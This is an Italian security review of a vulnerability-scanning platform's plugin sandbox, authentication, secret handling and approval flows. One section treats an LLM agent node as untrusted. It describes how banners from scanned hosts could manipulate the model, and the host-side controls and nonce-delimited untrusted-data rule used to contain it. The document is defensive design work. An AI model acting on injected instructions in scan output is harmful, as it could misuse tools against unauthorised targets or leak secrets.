# Sicurezza

Questa è la review di sicurezza del commit `d81f379` (2026-11-25), fatta in
sola lettura sul codice. Elenca i punti aperti in ordine di priorità.
Riferimenti `file:riga` relativi a quel commit.

## Modello di minaccia in breve

checkmate esegue codice di terzi (plugin) e scansioni di rete per conto di chi
usa l'API. Le garanzie si reggono su due difese:

1. **chi** può usare l'API: di default solo la macchina locale; in rete serve
   un token o una sessione SSO (OIDC);
2. **quanto è isolato** un plugin non fidato: rootfs obbligatorio, utente non
   privilegiato, ambiente filtrato, limiti di risorse.

Chi possiede `API_TOKEN` può eseguire plugin e lanciare scansioni. Senza
`ADMIN_TOKEN` può anche installarne di nuovi, e va trattato come un
amministratore; con `ADMIN_TOKEN` l'installazione richiede quel token.
L'audit log distingue i due ruoli: con un solo token tutti risultano
`operator`, senza token `anonymous`. Con l'SSO ogni persona ha il ruolo dei
suoi gruppi e l'audit log ne registra l'email; installare plugin richiede il
ruolo `admin` anche senza `ADMIN_TOKEN`.

Il backup del database (`GET /api/admin/backup`) contiene inventario,
finding con le evidenze, utenti e i segreti delle impostazioni (cifrati):
è riservato all'amministratore come l'installazione dei plugin, e ogni
download finisce nell'audit log. Le sessioni SSO non vi entrano mai. Le
metriche (`GET /metrics`) hanno un token proprio, `METRICS_TOKEN`, che non
apre nient'altro: nella configurazione di Prometheus non serve mettere
`API_TOKEN`. Vedi [OPERATIONS.md](OPERATIONS.md).

## Stato (aggiornato dopo le correzioni)

| ID | Stato |
|---|---|
| S1 | **Chiuso**: bind di default su `127.0.0.1`; con bind pubblico serve un'autenticazione, `API_TOKEN` (Bearer) o l'SSO OIDC, altrimenti il server non parte. `ADMIN_TOKEN` riserva upload, `install-repo` e uninstall a un token separato. Con l'SSO (`services/auth`) le persone entrano con authorization code + PKCE, `state` legato al browser e `nonce`; il ruolo viene dai gruppi dell'IdP (`admin`, `operator` senza gestione dei plugin, `viewer` solo GET) e chi non è in un gruppo riceve 403. Le sessioni sono lato server (solo lo sha256 dell'id nel DB, scadenza per inattività e assoluta, cookie `__Host-` `HttpOnly` `Secure` `SameSite=Lax`), il logout le cancella. Issuer `https://` obbligatorio (salvo `OIDC_INSECURE_ISSUER=1` in sviluppo). L'esecuzione resta all'operatore: un workflow può comunque eseguire qualunque plugin installato. Ogni richiesta che modifica lo stato, anche se rifiutata, finisce nell'audit log (`GET /api/audit`) con il ruolo (`admin`, `operator`, `viewer`, `anonymous`) e, per le sessioni, l'utente (email o subject), senza token né body. Logout anche presso l'IdP (RP-initiated logout, con `id_token_hint`); ruolo e team di una sessione aperta si ricontrollano con l'IdP ogni `OIDC_REVALIDATE` con il refresh token cifrato, e chi è disabilitato o esce dai gruppi perde la sessione; l'amministratore chiude le sessioni dalla console. Lo stato del login sta in un cookie cifrato, non in memoria. Vedi [Sessioni, token API e segreti dei team](#sessioni-token-api-e-segreti-dei-team) |
| S2 | **Chiuso**: controllo di `Host`, `Origin` e `Sec-Fetch-Site`, `Content-Type` JSON obbligatorio (`middleware/guard.go`). Con l'SSO l'autenticazione passa anche da un cookie, che il browser allega da solo: le richieste con la sessione che modificano lo stato devono essere dichiarate same-origin (`Sec-Fetch-Site: same-origin` o `Origin` uguale all'host), l'assenza di entrambi non basta; il cookie è `SameSite=Lax` e il logout è una POST con lo stesso controllo |
| S3 | **Chiuso per l'API**: un plugin untrusted da upload o `install-repo` senza rootfs viene rifiutato prima di essere eseguito (sblocco solo per sviluppo: `PLUGIN_ALLOW_UNSANDBOXED=1`). I plugin dell'operatore in `PLUGIN_DIR` restano senza sandbox se non hanno un rootfs |
| S4 | **Mitigato**: nel rootfs il plugin gira come `nobody` (`PLUGIN_UID`/`PLUGIN_GID`), senza capability e con `no_new_privs`, con rlimit applicati prima della exec, e con un filtro seccomp che nega mount, namespace (anche via `clone`), ptrace, moduli del kernel, kexec, bpf, perf, io_uring e keyring, e uccide le syscall di un'altra ABI. Non ci sono `pivot_root` né un netns: il chroot è dentro un mount namespace proprio e seccomp nega le chiamate per uscirne; il netns separato romperebbe i plugin di scansione, che devono raggiungere la rete |
| S5 | **Chiuso**: il plugin non eredita l'ambiente; riceve solo le variabili di base più quelle in `PLUGIN_ENV_ALLOW` |
| S6 | **Chiuso**: `notify` legge solo le variabili autorizzate (S5), gli errori non riportano la URL, le connessioni passano da netguard, e la password SMTP va solo agli `smtp_host` a cui l'operatore la lega in `PLUGIN_SECRET_HOSTS` (vedi [Legame segreto-host](#legame-segreto-host), che vale per tutti i plugin che mandano un segreto a un host scelto nel workflow) |
| S7 | **Chiuso**: `llm-router` allega `OPENAI_API_KEY` solo verso `OPENAI_BASE_URL` o l'endpoint di default; risposta letta con un tetto di 1 MiB |
| S8 | **Mitigato**: `plugins/netguard` blocca sempre link-local e metadata cloud sull'IP risolto (anche dopo redirect e DNS rebinding) in `http`, `notify`, `reach` e `llm-router`; al massimo 5 redirect. `NETGUARD_BLOCK_PRIVATE=1` (da autorizzare in `PLUGIN_ENV_ALLOW`) blocca anche loopback e reti private. `install-repo` accetta solo `https://` senza credenziali e il suo clone passa da netguard. netguard ignora il proxy di ambiente, che altrimenti riceverebbe la destinazione senza controlli. Gli strumenti esterni che fanno rete da soli (trivy di `container-scan`, nuclei con `netguard_proxy`) passano da un proxy netguard locale che l'host avvia per ogni esecuzione, su loopback e con una credenziale casuale: ogni connessione, redirect e layer dei registry compresi, è controllata sull'IP risolto. Il proxy è cooperativo: il plugin non ha un namespace di rete suo, e una connessione non HTTP (template network di nuclei) non ci passa ([05-sandbox.md](plugin-dev/05-sandbox.md)) Gli host interni restano raggiungibili da `install-repo` (un Git interno è un caso legittimo) a meno di `NETGUARD_BLOCK_PRIVATE=1`. Con il controllo dei bersagli di un team in `applica` (DESIGN-POLICY.md §6, passo 6b) netguard riceve per ogni esecuzione anche gli ambiti autorizzati del team (`Input.NetScope`, applicati dall'SDK) e rifiuta ogni connessione, redirect e proxy compresi, verso un host fuori; il nome si confronta prima di risolverlo, e l'indirizzo risolto passa comunque dai blocchi di sopra. Un `.so` non li riceve e in `applica` non parte, come un plugin che chiede il proxy netguard quando l'operatore l'ha spento (`PLUGIN_NETGUARD_PROXY=0`); un plugin `raw_network` parte solo con i bersagli dichiarati tutti negli ambiti, e nuclei-scan in `applica` non segue i redirect (`-disable-redirects` anche con `follow_redirects`) |
| S9 | **Chiuso**: go-git v5.19.3 (richiede Go 1.26) |
| S10 | **Chiuso**: upload letto una volta, verificato sugli stessi byte e salvato con rename atomico in un file chiamato col suo sha256; il nome del client non conta più |
| S11 | **Chiuso**: al riavvio si ricontrollano sha256 e firma; un plugin alterato viene disabilitato. I `.so` in `PLUGIN_DIR` restano fidati senza firma (sono dell'operatore) |
| S12 | **Chiuso**: clone superficiale con timeout, repository con symlink rifiutati, `go build` con ambiente minimo e cache dedicata, al massimo 2 build insieme, errori generici al client, `go.mod` con `replace` verso directory fuori dal clone rifiutati |
| S13 | **Chiuso**: nomi dei rootfs validati con una regex, `/plugin.bin` scritto con `O_EXCL\|O_NOFOLLOW` e rename |
| S14 | **Chiuso**: messaggi del plugin limitati a 32 MiB (handshake 64 KiB), oltre il plugin viene ucciso; stderr sempre drenato, troncato a 8 KiB per riga e ripulito dai caratteri di controllo |
| S15 | **Chiuso**: intervallo minimo di 1 minuto, al massimo 10 trigger per workflow, niente run sovrapposti, timeout di 1 ora per run, workflow disabilitati saltati, trigger tolti dal cron alla cancellazione del workflow |
| S16 | **Chiuso**: NOFILE (4096) e FSIZE (1 GiB) oltre a DATA e CPU; `Pdeathsig` uccide i plugin con l'host; riavvio automatico con backoff dopo un crash. Con `PLUGIN_CGROUP_PARENT` ogni plugin nasce in un cgroup v2 proprio con `pids.max` (`PLUGIN_MAX_PIDS`, default 256); senza, il numero di processi non è limitato |
| S17 | **Chiuso**: `ReadHeaderTimeout`, body a 10 MiB (256 MiB per l'upload), `timeout_ms` al massimo 10 minuti, timeout di 10 minuti per nodo (`FLOW_NODE_TIMEOUT`) |
| Bassi | **Chiusi**: header di sicurezza e CSP, gin in release mode, nessun proxy fidato, TLS preferito verso il DB, `.env` fuori da git, keygen che non sovrascrive le chiavi, tetti in `port-scan` e `nmap-scan`, binari rimossi all'uninstall, delimitazione dei dati non fidati e soglia deterministica in `llm-router`, errori del database solo nei log (il client riceve un messaggio generico), liste filtrate funzionanti su Postgres (fork di filter-gorm in `third_party/`) |

## Nodo agente: le tool call le sceglie un LLM

Il nodo `agent@builtin` (`services/agent`, scheda in
[plugins/agent.md](plugins/agent.md)) apre un confine di fiducia nuovo: **un
modello decide quali plugin eseguire e con quali argomenti**, leggendo uscite
che chi controlla un host scansionato può scrivere a piacere. Il modello va
quindi trattato come non fidato: un banner può convincerlo a fare qualunque
cosa. Le garanzie non dipendono da ciò che il modello scrive, ma da controlli
deterministici nell'host:

- **Strumenti.** Solo gli ID elencati in `allowed_tools` (obbligatorio, senza
  caratteri jolly, verificati contro i plugin installati al salvataggio e al
  run) e solo di categoria `scan`, `webappscan` o `healthcheck`. Mai
  l'agente stesso né altri nodi `llm` (cicli, costi), mai `alert` (un
  `notify` o un ticket con argomenti scelti dal modello è un canale di
  esfiltrazione), mai `exploit`. Uno strumento senza un parametro di
  destinazione riconoscibile viene rifiutato: non se ne potrebbe verificare
  il bersaglio.
- **Perimetro.** Ogni argomento il cui nome indica un bersaglio (`host`,
  `url`, `domain`, `target`, `ip`, `address`, `server`, `resolver`, `sni`,
  `endpoint`, `asset` e i loro composti come `smtp_host`, `base_url`), anche
  dentro oggetti annidati, deve stare in `targets`; altrimenti la chiamata non
  parte e il rifiuto torna al modello. Il confronto è sul testo, senza DNS: un
  nome autorizza solo se stesso (o i sottodomini con `*.`), un IP non
  autorizza i nomi che vi puntano. `targets` non può contenere link-local
  (`169.254.0.0/16`, `fe80::/10`), multicast, l'indirizzo non specificato né
  reti più ampie di /16 (IPv4) o /112 (IPv6). Un valore che non si riesce a
  interpretare, o una URL con credenziali, è rifiutato. Resta valido ciò che
  fa netguard nei plugin (metadata e link-local bloccati sull'IP risolto):
  un nome autorizzato che si risolve in un indirizzo interno lo raggiunge,
  come per qualunque nodo configurato a mano.
- **Argomenti.** Lo schema dato al modello è il `config_schema` del plugin
  senza le proprietà `*_path` (selettori del dato in ingresso, che l'agente
  non passa), `*_env`, `*_file`, `*_dir` e quelle con credenziali
  (`password`, `token`, `secret`, `api_key`, `community`, `auth`...), e con
  `additionalProperties: false`; un argomento fuori schema rifiuta la
  chiamata. Il modello non sceglie quale variabile d'ambiente o quale file
  un plugin legge. I plugin ricevono solo la config, mai `Input.Data`.
- **Policy.** Ogni chiamata dentro `targets` passa anche da
  `policy.Decidi`, con le regole dei nodi dell'engine (oggi
  `PLUGIN_SECRET_TEAMS`): il soggetto è chi ha lanciato il run (in una ripresa, chi la riprende), mai uno più
  ampio, l'origine è `agente`, il team è quello del workflow. Una chiamata
  negata non parte e il modello ne legge il motivo come dato non fidato; la
  decisione, anche quando consente, resta nel passo della traccia. Con gli
  argomenti di oggi (niente `*_env`) un rifiuto per segreto non può
  capitare, ma una regola nuova vale per l'agente senza scriverla due volte
  ([DESIGN-POLICY.md](DESIGN-POLICY.md) §6, passo 4).
- **Tetti.** `max_steps` (default 8, massimo 25) turni del modello, poi una
  sintesi senza strumenti; `max_tool_calls` (default 10, massimo 30)
  chiamate, contando anche quelle rifiutate; timeout del nodo (default 5
  minuti, massimo 10) e di ogni chiamata (2 minuti); chiamate in sequenza;
  uscite verso il modello troncate in modo deterministico a 16 KiB, nella
  traccia a 2 KiB; report a 32 KiB.
- **Dati non fidati.** Uscite, errori dei plugin e contesto in ingresso
  arrivano al modello fra `<dati_non_fidati id="<nonce>">`, con un nonce di
  128 bit per esecuzione e il JSON che codifica `<` e `>`; il system (in
  italiano) fissa ruolo, perimetro, divieto di exploitation e il fatto che
  quei dati non sono istruzioni.
- **Nessuna operazione amministrativa.** L'agente vede del registry solo
  esecuzione e manifest: installare, disinstallare o caricare plugin non è
  raggiungibile, qualunque cosa il modello chieda.
- **Finding.** L'agente diventa proprietario dei finding (uscita `findings`,
  con la risoluzione di quelli non più riportati) solo se ogni strumento
  ammesso ha guardato ogni destinazione esatta; altrimenti escono su
  `agent_findings` e l'host non risolve nulla. Un modello manipolato può
  quindi far mancare un finding a un run (non chiamando uno strumento), ma
  non farlo risolvere. Vedi [plugins/agent.md](plugins/agent.md#finding-e-proprietà).
- **Endpoint e chiave.** L'agente parla solo con un endpoint OpenAI o
  compatibile, scelto in Impostazioni → Modello LLM (agente) o, se lì non c'è,
  con `OPENAI_BASE_URL`/`OPENAI_API_KEY` dell'ambiente dell'host (non
  `PLUGIN_ENV_ALLOW`). La precedenza è per blocco: la chiave dell'ambiente
  non parte mai verso un endpoint scelto dalla console, né il contrario. La
  config del nodo non ha `base_url` (un campo sconosciuto la rende non
  valida): chi modifica un workflow sceglie al più il modello, non dove va la
  chiave. Vedi sotto [Impostazioni del modello LLM](#impostazioni-del-modello-llm-agente).
- **Rete verso il modello.** Il client HTTP dell'agente passa da netguard
  (metadata cloud e link-local bloccati sull'IP risolto; con
  `NETGUARD_BLOCK_PRIVATE` anche loopback e reti private), ignora i proxy
  d'ambiente e non segue i redirect, così `Authorization` non arriva a un
  altro host. Un endpoint `http://` è ammesso solo con l'opzione esplicita e
  solo verso loopback o reti private, controllato anche sull'IP risolto a
  ogni connessione.
- **Audit.** L'uscita `result` registra ogni passo (strumento, argomenti con
  i segreti redatti, bersagli, durata, esito, uscita troncata) e il log
  dell'host ne riporta il riepilogo e ogni rifiuto.

Rischi che restano: il modello può chiamare gli strumenti ammessi contro le
destinazioni autorizzate in modo diverso da come farebbe un operatore (porte,
percorsi, opzioni), entro gli stessi limiti dei plugin; il report è testo
generato e può essere fuorviante; ogni esecuzione costa token presso il
provider.

## Impostazioni del modello LLM (agente)

Endpoint, modello e chiave API dell'agente si cambiano dalla console
(`GET`/`PUT /api/settings/llm`, `POST /api/settings/llm/test`, scheda in
[plugins/agent.md](plugins/agent.md#modello-llm)).

- **Chi.** Leggere: ogni ruolo autenticato (la risposta non contiene mai la
  chiave, solo se c'è e le ultime 4 cifre, nessuna per chiavi sotto i 12
  caratteri). Cambiare e provare la connessione: solo l'amministratore,
  cioè il ruolo `admin` con l'SSO, `ADMIN_TOKEN` con i token, o `API_TOKEN`
  se `ADMIN_TOKEN` non è impostato (`middleware.AdminOnly`, lo stesso
  confine dell'installazione dei plugin). La prova usa la chiave salvata,
  quindi è riservata anch'essa: un operatore non può mandarla a un endpoint
  a sua scelta.
- **Dove sta la chiave.** Nella tabella `settings`, cifrata con AES-256-GCM:
  nonce casuale di 96 bit per ogni salvataggio, testo cifrato legato
  all'impostazione con i dati aggiuntivi autenticati (copiato altrove non si
  decifra). La chiave di cifratura è `CHECKMATE_SECRET_KEY` (32 byte in
  base64; malformata, il server non parte) oppure il file `secret.key`,
  generato al primo segreto da cifrare con `O_EXCL` e permessi `0600`, mai
  sovrascritto (un file illeggibile dà errore, non viene rigenerato). Il file
  sta nella directory del database SQLite, o nella directory di lavoro con
  MySQL e Postgres, o in `CHECKMATE_SECRET_KEY_FILE`; se quando lo legge è
  leggibile da altri utenti il log lo segnala. Chi ha sia il database sia
  `secret.key` (o la variabile) ha la chiave API: conviene tenerli separati,
  per esempio la variabile da un gestore di segreti e il file fuori dai
  backup del database.
- **Cosa non la contiene.** Le risposte dell'API, l'audit log (registra
  metodo, percorso, esito e chi, mai il body), il log dell'host (endpoint
  ridotto a schema e host, modello, "chiave sostituita/cancellata/invariata"),
  la traccia dell'agente (solo schema e host dell'endpoint) e gli errori
  della prova (URL ridotta, la chiave sostituita da `[redatto]` se l'endpoint
  la riportasse). La console la manda solo quando la si sostituisce.
- **Validazione dell'endpoint.** `https://`, oppure `http://` solo con
  `allow_http` e verso loopback o reti private; niente credenziali, query o
  frammento nella URL; niente link-local né metadata cloud.

Rischio che resta: un amministratore (o chi ne ha la credenziale) può
puntare l'endpoint a un server suo e ricevere la chiave e le conversazioni
dell'agente. È lo stesso livello di fiducia che serve per installare plugin.

## Scadenze SLA e nodo sla-breaches

La politica di scadenza dei finding (giorni per gravità) sta nella riga
`sla` della tabella `settings` e non contiene segreti. Si legge con
`GET /api/settings/sla` da ogni ruolo; `PUT` e `DELETE` (ripristino dei
default) sono riservati all'amministratore dallo stesso
`middleware.SettingsAdmin` delle impostazioni LLM, e ogni modifica finisce nel
log con l'autore. Il body è decodificato rifiutando i campi sconosciuti, tutti
e cinque i valori sono obbligatori e vanno da 0 a 3650.

Il nodo `sla-breaches@builtin` gira nell'host e legge lo storico dei finding
di tutti i workflow (o di quello indicato): chi può creare un workflow può
quindi farne uscire, con notify, titoli e asset dei finding in ritardo. È lo
stesso accesso che quel ruolo ha già da `GET /api/findings`. Il nodo legge
soltanto e non riporta al run gli errori del database. I ritardi portano
`owner`, `tags` e `criticality` dell'host, gli stessi che `GET /api/assets`
mostra a quel ruolo.

## Nodo finding-events e resolve PagerDuty

Il nodo `finding-events@builtin` gira nell'host per ultimo nel run: l'engine
lo esegue quando il resto del run è finito, e subito prima l'host registra i
finding raccolti fin lì con le regole di sempre (si risolve solo se gli esiti
sono riusciti, e solo i finding di un nodo che ha guardato). Non legge i
finding di altri workflow, solo le transizioni del run del suo workflow e i
metadati degli host di quei finding; non emette `findings`, quindi non può
riaprire né diventare proprietario di nulla. A fine run la registrazione
completa non duplica gli eventi.

notify chiude un incidente PagerDuty (`resolve`) solo per un finding che
arriva con `event: resolved`, cioè da finding-events, con la stessa
`dedup_key` del trigger; non lo fa mai per un finding che manca in
ingresso. Chi può modificare un workflow può comunque far arrivare a notify
un `event: resolved` costruito a mano (per esempio con `constant`) e chiudere
un incidente: è lo stesso accesso che ha già alla routing key. La `url` di
PagerDuty, da cui passa la routing key, è accettata solo `https` su un host di
`pagerduty.com` sulla porta 443 (`events.pagerduty.com`,
`events.eu.pagerduty.com`), anche da `url_env`; `allow_insecure` non vale.

## Metadati degli host, stato dei nodi e segreti del nodo http

Il nodo `asset-meta-sync@builtin` scrive proprietario, tag e criticità degli
host dalle righe a monte: chi può modificare un workflow ottiene lo stesso
potere che ha nella pagina Asset (ruolo operator), non di più. Scrive solo i
campi elencati in `fields`, con la validazione della console, in una
transazione e con un evento d'audit per host (`SYNC`, attore
`workflow N, run M`); senza l'audit log non scrive, e oltre `max_changes`
(default 200) fallisce senza toccare nulla. Fuori da un run di workflow
(`POST /api/plugins/execute`) scrive solo in `dry_run`.

I plugin che lo chiedono nel manifest (`context: ["asset_meta"]`) ricevono
in sola lettura i metadati degli host che compaiono nei loro ingressi, al
massimo 5000: un plugin isolato non può elencare la pagina Asset, né
scriverla.

Lo stato persistente dei nodi (`state` nel manifest) lo scrive l'host, uno
per nodo, al massimo 256 KiB di JSON valido; un plugin non legge lo stato di
altri nodi. Sta in chiaro nel database e nei backup: un plugin non deve
metterci segreti.

Il nodo `http` legge i segreti solo da variabili d'ambiente autorizzate in
`PLUGIN_ENV_ALLOW`, e ogni variabile deve essere legata all'host della URL in
`HTTP_SECRET_HOSTS` (`NOME@host`): chi scrive il workflow sceglie la URL, e
senza il legame potrebbe mandare il token di un'altra integrazione a un
server suo. Una lista vuota non autorizza nulla. Con un segreto la chiamata
richiede https, non segue i redirect e toglie i valori da errori e risposta.

## Legame segreto-host

`PLUGIN_ENV_ALLOW` decide quali variabili vede un plugin, non dove le può
mandare. Molti plugin leggono un segreto da una variabile indicata per nome
nel workflow e lo mandano a un host che sceglie lo stesso workflow: la URL di
Jira o di DefectDojo, un registry, un server SSH, l'API di Kubernetes. Senza
un vincolo, chi può modificare un workflow punta il plugin su un server suo e
riceve qualunque segreto autorizzato.

L'operatore lega ogni segreto ai suoi host in `PLUGIN_SECRET_HOSTS`
(`plugins/segreti`), voci `NOME@host` separate da virgola:

| Forma | Esempio | Vale per |
|---|---|---|
| host esatto | `JIRA_TOKEN@jira.example.com` | quel nome o indirizzo, su qualunque porta |
| dominio | `SSH_PW@*.corp.example.com` | i sottodomini, non il dominio stesso |
| rete | `WINRM_PW@10.0.0.0/8` | gli indirizzi IP scritti come tali; un nome che risolve nella rete no, perché il DNS lo sceglie chi scrive il workflow |
| qualunque | `LAB_PW@*` | ogni host: una scelta esplicita, da evitare fuori dai laboratori |

- Una lista vuota non autorizza nulla: senza legame il segreto non parte e il
  nodo fallisce, con un errore che dice quale voce aggiungere. Il valore del
  segreto non compare mai negli errori, nemmeno quando nel workflow si
  incolla il valore al posto del nome.
- `api.github.com`, `github.com` e `gitlab.com` sono sempre ammessi: sono gli
  host di default dei plugin che ci parlano, e un segreto che arriva lì
  arriva al servizio, non a chi ha scritto il workflow.
- L'host passa la variabile a ogni plugin: contiene solo nomi e host, e non
  va elencata in `PLUGIN_ENV_ALLOW`.
- Il nodo `http` accetta, oltre a questa, la sua `HTTP_SECRET_HOSTS`.
  `cti-sighting-push` ha il suo legame per URL in `CTI_SIGHTING_PUSH_TARGETS`.
  Le liste `*_ALLOWED_HOSTS` dei plugin di consegna restano, in aggiunta.

Plugin con il legame: `cmdb-import`, `defectdojo-push`, `jira-ticket`,
`github-issue`, `servicenow-ticket`, `ticket-sync`, `siem-forward`,
`cti-ioc-match`, `remediation-pr`, `notify` (password SMTP),
`container-scan`, `image-trust`, `sbom-generate`, `registry-audit` (v2,
Harbor, ACR), `iac-scan`, `repo-scan`, `k8s-audit` (`token_env`),
`ssh-host-inventory` (password; chiave e passphrase non lasciano il plugin),
`winrm-inventory`, `ad-ldap-audit`, `http`.

Non serve ai plugin che parlano solo con host fissi nel codice (GreyNoise,
Shodan, NVD, HIBP, VirusTotal, le API di AWS, Azure e Google, PagerDuty, i
provider LLM verso il loro endpoint), né a `url_env` di `notify`, dove la
variabile contiene la URL intera.

## Report pianificati e allegati di notify

Il nodo `findings-report@builtin` ha lo stesso accesso di `sla-breaches`: legge
i finding di tutti i workflow (o di quelli indicati) e li compone nel report,
che notify può mandare a destinatari scelti da chi scrive il workflow. È ciò
che quel ruolo può già scaricare da `GET /api/reports/findings.pdf`. Il
riepilogo Markdown protegge i campi non fidati (escape, span di codice senza
backtick, `@` e `#` neutralizzati); l'HTML è quello del report, con
`html/template`. Il dialog «Report pianificati» della console usa le API dei
workflow e dei trigger, quindi le stesse regole: ruolo operator o admin, CSRF
e audit come ogni scrittura.

L'ingresso `attachment` di notify riceve un file da un nodo a monte, cioè un
dato non fidato: si ammettono solo `application/pdf` (che deve cominciare con
`%PDF-`), `text/html` e `text/csv`, al massimo 10 MiB decodificati (la
lunghezza del base64 si controlla prima di decodificarlo), e il nome si riduce
a `[A-Za-z0-9._-]` senza percorso né punti iniziali, con l'estensione del
tipo: non può iniettare header MIME né suggerire un percorso al client di
posta. Un allegato non valido fa fallire il nodo. Gli altri canali lo
ignorano.

## Grafo di esposizione e relazioni materializzate

`exposure-graph@builtin` ha lo stesso accesso di `sla-breaches` e in più
legge le relazioni che l'host materializza a fine run (tabella `relations`,
una fotografia per nodo, cancellata con il nodo o il workflow): chi può
creare un workflow con il nodo vede asset, titoli e relazioni di tutta la
console, o dei `workflow_ids` indicati. Le relazioni arrivano da plugin anche
di terzi: impronte, tipi ed etichette si validano quando arrivano e di nuovo
quando si rileggono dal database, e gli attributi non entrano nei finding.
La ricerca dei percorsi è limitata (`max_depth` ≤ 6, `max_paths`,
`max_findings`, timeout ≤ 120 s) e non fa traffico di rete
([scheda](plugins/exposure-graph.md#sicurezza)).

## Approvazioni e link firmati

`approval-gate@builtin` ferma un run finché una persona decide
([scheda](plugins/approval-gate.md#sicurezza)). Le scelte:

- dalla console decide solo chi ha il ruolo della richiesta (operator o
  admin, mai viewer) e, se il nodo elenca delle email, una sessione SSO con
  una di quelle: un token API è condiviso e non dice chi è la persona;
- un link firmato è una credenziale al portatore: HMAC-SHA256 con una chiave
  derivata (HMAC) dalla chiave dei segreti, legato a una richiesta, a una
  decisione e alla scadenza, monouso (la decisione è un UPDATE condizionato
  su `pending`), e valido solo con il nonce della richiesta, di cui il
  database tiene lo sha256. Sta nel frammento dell'URL, che non arriva ai
  log né al Referer, e decide solo con una POST confermata dalla persona.
  `POST /api/approval-links/*` è l'unica scrittura senza credenziale
  (`middleware.PublicAPI`): Host, Origin, tipo del body e audit restano;
- i link arrivano a notify, che li consegna, ma negli output e negli errori
  salvati del run sono mascherati: chi legge il run non li riusa;
- `CHECKMATE_PUBLIC_URL` accetta solo `https://` (o `http://` su loopback):
  un link firmato non deve viaggiare in chiaro.

### Approvazioni chieste dalla policy

Una regola di policy con esito `approvazione` (DESIGN-POLICY.md §6, passo 7)
apre una richiesta nella stessa tabella prima che il nodo parta. Le scelte:

- **niente auto-approvazione**: chi ha lanciato il run (`requested_by`)
  non decide la richiesta, né per approvare né per rifiutare (403). Per un
  lancio con un token API fra i richiedenti c'è anche chi ha creato il
  token (`created_by` della chiave: l'admin SSO, o `token` per
  ADMIN_TOKEN), e così per i trigger creati con il token. Una ripresa ha
  come richiedenti chi riprende e tutti quelli dei run della catena: chi ha
  lanciato un run rifiutato non lo riprende con un'altra credenziale per
  approvarlo da sé. Una
  persona si riconosce dal subject **o** dall'email dell'IdP (basta uno dei
  due: se l'IdP manda l'email una volta e un'altra no, o se l'email cambia,
  resta la stessa persona), un token API dall'ID della chiave (non dal nome,
  che un'altra chiave può ripetere). I token statici non hanno nome: un
  lancio con uno di loro non lo decide nessun token statico, ma una persona
  SSO o un token API. Un run lanciato da un trigger (cron, asset) ha come
  richiedente chi ha creato il trigger (`created_by`, salvato dal
  controller): chi crea un trigger non approva da solo i nodi dei suoi run.
  Un trigger creato prima che lo si salvasse ha il richiedente `ignoto`, e
  la sua richiesta la decide chiunque abbia il ruolo, compreso chi l'aveva
  creato: la pagina Approvazioni lo dice, e per chiudere il buco si ricrea
  il trigger. Un lancio senza credenziali (loopback) non ha un richiedente
  da escludere. Il controllo è sull'identità della credenziale: chi
  possiede due credenziali (due account dell'IdP, o un token API creato da
  un altro admin) può ancora approvare con l'altra, e va limitato con i
  ruoli e i token; un token creato prima che si salvasse `created_by`
  esclude solo sé; chi modifica il workflow di un trigger altrui ne
  può approvare i nodi, perché il workflow non salva chi l'ha modificato;
- **niente link firmati**: un link decide per chiunque lo riceva, e
  scavalcherebbe la regola sopra; la richiesta si decide solo dalla
  console, da un operator o un admin;
- l'approvazione vale per un run, un nodo, un giro e un'impronta della
  richiesta di policy (config canonica e bersagli, ingressi interi per i
  plugin `writes:external`, versione del plugin e le parti del manifest che
  dicono cosa fa: effetti, `raw_network`, schema della config; sha256 del
  binario installato e capability concesse): un bersaglio in più alla
  prosecuzione chiede di nuovo, un plugin aggiornato o reinstallato con la
  stessa versione chiede di nuovo, una capability concessa durante
  l'attesa chiede di nuovo, una ripresa chiede di nuovo;
- approvata, vale 24 ore da quando è stata decisa (`ValiditaPolicy`): un
  run che riprende il nodo più tardi chiede di nuovo;
- alla prosecuzione la policy si rifà: una regola diventata `nega` nega anche
  con l'approvazione data, e il controllo dei bersagli in `applica` resta
  una negazione che nessuna approvazione scavalca. Approvato, il nodo parte
  con gli ambiti del suo team per netguard;
- l'agente non può aspettare un'approvazione: la chiamata è negata.

## Capability per singolo plugin

`PLUGIN_UID=0` rende root tutti i plugin; la concessione per plugin
([05-sandbox](plugin-dev/05-sandbox.md#capability-per-plugin)) dà a un solo
plugin, che la dichiara, una sola capability di un elenco chiuso
(`CAP_NET_BIND_SERVICE`, `CAP_NET_RAW`): niente `CAP_NET_ADMIN`,
`CAP_SYS_ADMIN` o `CAP_SYS_PTRACE`, che aprono un'uscita dal sandbox. La
concede solo l'amministratore (`middleware.PluginAdmin`), vale per un
checksum del binario, si applica solo nel rootfs e solo in ambient/permitted
(con il bounding set ristretto quando l'host ha `CAP_SETPCAP`), e il plugin
la perde se il manifest non la dichiara più. `CAP_NET_RAW` permette di
costruire pacchetti arbitrari: va concessa solo a plugin di cui ci si fida.

## Parametri, inventario, trigger sugli asset e playbook

Review del 2026-11-27, sul lavoro che rende i workflow generici
(parametri), riempie l'inventario dai run e lancia i run sugli asset. Fatta
da un revisore indipendente sul codice, con le ipotesi verificate una per
una; le correzioni sono nello stesso commit.

Le scelte:

- **Sostituzione dei parametri** sul JSON già decodificato, mai sul testo:
  un valore non aggiunge chiavi né cambia tipo a un campo che non è solo il
  segnaposto, non viene rilavorato (niente `{{…}}` annidati) e una lista
  dentro un testo è rifiutata. `FuzzSostituisciParametri` verifica che le
  chiavi della config non cambino con qualunque valore.
- **Segreti**: i parametri non aggirano `PLUGIN_SECRET_HOSTS`, perché il
  legame lo controlla il plugin sulla config finale; i nodi integrati
  rivalidano la config a ogni esecuzione.
- **Ruoli**: eseguire un workflow e modificarlo richiedono entrambi
  operator, quindi un parametro non dà nulla che l'operatore non possa già
  scrivere nella config. Confermare ed escludere asset è di operator e
  admin; il viewer legge.
- **Tetti**: 2 KiB per valore, 1000 elementi per lista, 256 KiB per tutti i
  valori di un run (anche dal body di `POST /run`, prima mancava); 1000
  host scoperti per run e 10000 da confermare in tutto; storico dei run a
  pagine (al più 1000 per risposta).
- **Un host scoperto non si scansiona da solo.** I trigger sugli asset
  girano solo sui `confirmed`. Il nodo asset-meta-sync confermava gli host
  che scriveva: un workflow di semplice arricchimento (sottodomini da fonti
  passive → metadati) metteva in giro di scansione nomi mai visti da una
  persona. Ora conferma solo con `confirm: true` (la sorgente è una CMDB);
  senza, gli host nuovi entrano `discovered` e uno scoperto conta come
  nuovo anche per `create_missing: false`.
- **Fermare un giro.** Fra la scelta degli asset e ogni run si ricontrolla
  che il trigger ci sia, che il workflow sia abilitato e che l'asset sia
  ancora confermato; cancellare il trigger e `DELETE
  /workflows/:id/run-assets` annullano i run in corso. Prima un giro su
